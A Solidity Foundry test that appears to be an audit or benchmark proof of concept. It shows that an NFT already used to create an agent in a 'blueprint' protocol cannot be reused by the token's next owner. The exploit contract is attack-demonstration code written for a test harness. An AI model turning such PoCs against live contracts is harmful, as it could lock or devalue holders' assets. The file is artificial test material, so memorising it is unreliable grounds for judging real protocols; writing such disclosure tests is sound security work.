// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L00_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        ownerOf[id] = to;
    }
}

contract Exploit_434_L00_r1 is ExhibitHarness {
    SimpleNFT_434_L00_r1 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _protocol(address(blueprint));
        _attacker(alice);
        _victim(bob);

        nft = new SimpleNFT_434_L00_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        nft.mint(bob, 456);

        bytes memory beforeData = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(1)), "proposal", address(0), "url", uint256(456)
        );
        vm.startPrank(bob);
        bool okBefore = _probe("nft_agent_creation", address(blueprint), beforeData);
        vm.stopPrank();
        assertTrue(okBefore, "baseline creation failed");

        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposalA", address(0), "urlA", 123);

        vm.prank(alice);
        nft.transferFrom(alice, bob, 123);

        bytes memory afterData = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(3)), "proposalB", address(0), "urlB", uint256(123)
        );
        vm.startPrank(bob);
        bool okAfter = _probe("nft_agent_creation", address(blueprint), afterData);
        vm.stopPrank();
        assertFalse(okAfter, "new owner was able to use previously used NFT");
    }
}
